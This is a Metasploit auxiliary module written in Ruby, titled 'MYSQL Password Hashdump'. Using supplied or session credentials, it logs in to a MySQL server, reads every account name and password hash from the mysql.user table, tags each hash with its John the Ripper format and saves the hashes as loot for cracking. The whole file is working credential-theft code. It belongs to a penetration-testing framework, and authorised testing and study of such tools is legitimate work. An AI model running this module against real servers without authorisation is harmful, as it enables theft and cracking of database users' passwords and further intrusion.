##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::MYSQL
  include Msf::Auxiliary::Report
  include Msf::Auxiliary::Scanner
  include Msf::OptionalSession::MySQL

  def initialize
    super(
      'Name' => 'MYSQL Password Hashdump',
      'Description' => %(
          This module extracts the usernames and encrypted password
        hashes from a MySQL server and stores them for later cracking.
      ),
      # theLightCosine - module implementation
      'Author' => ['theLightCosine'],
      'License' => MSF_LICENSE,
      'Notes' => {
        'Stability' => [CRASH_SAFE],
        'SideEffects' => [ARTIFACTS_ON_DISK],
        'Reliability' => [REPEATABLE_SESSION]
      }
    )
  end

  def run_host(ip)
    # If we have a session make use of it
    if session
      print_status("Using existing session #{session.sid}")
      self.mysql_conn = session.client
    else
      # otherwise fallback to attempting to login
      return unless mysql_login_datastore
    end

    service_data = {
      address: mysql_conn.peerhost,
      port: mysql_conn.peerport,
      service_name: 'mysql',
      protocol: 'tcp',
      workspace_id: myworkspace_id
    }

    credential_data = {
      module_fullname: self.fullname,
      origin_type: :service,
      private_data: datastore['PASSWORD'],
      private_type: :password,
      username: datastore['USERNAME']
    }

    credential_data.merge!(service_data)

    credential_core = create_credential(credential_data)

    login_data = {
      core: credential_core,
      last_attempted_at: DateTime.now,
      status: Metasploit::Model::Login::Status::SUCCESSFUL
    }
    login_data.merge!(service_data)

    create_credential_login(login_data)

    # Grab the username and password hashes and store them as loot
    version = mysql_get_variable("@@version")

    if version.nil?
      print_error("There was an error reading the version")
      return
    end

    # Starting from MySQL 5.7, the 'password' column was changed to 'authentication_string'.
    if version[0..2].to_f > 5.6
      res = mysql_query("SELECT user,authentication_string from mysql.user")
    else
      res = mysql_query("SELECT user,password from mysql.user")
    end

    if res.nil?
      print_error("There was an error reading the MySQL User Table")
      return
    end

    service_data = {
      address: ::Rex::Socket.getaddress(mysql_conn.peerhost, true),
      port: mysql_conn.peerport,
      service_name: 'mysql',
      protocol: 'tcp',
      workspace_id: myworkspace_id
    }

    credential_data = {
      origin_type: :service,
      module_fullname: self.fullname,
      private_type: :nonreplayable_hash
    }

    credential_data.merge!(service_data)

    if res.size > 0
      res.each do |row|
        username = row[0]
        hash_string = row[1].to_s
        jtr_format = Metasploit::Framework::Hashes.identify_hash(hash_string)

        if jtr_format.empty?
          vprint_status("Skipping #{username}: unsupported or empty password hash")
          next
        end

        credential_data[:username] = username
        credential_data[:private_data] = hash_string
        credential_data[:jtr_format] = jtr_format
        print_good("Saving HashString as Loot: #{username}:#{printable_hash(hash_string)}")
        credential_core = create_credential(credential_data)
        login_data = {
          core: credential_core,
          status: Metasploit::Model::Login::Status::UNTRIED
        }
        login_data.merge!(service_data)
        create_credential_login(login_data)
      end
    end
  end

  private

  # Renders non-printable bytes in a hash as escapes so control characters
  # from a MySQL salt do not corrupt console output.
  def printable_hash(hash)
    hash.each_byte.map { |byte| byte.between?(0x20, 0x7e) ? byte.chr : format('\\x%02x', byte) }.join
  end
end
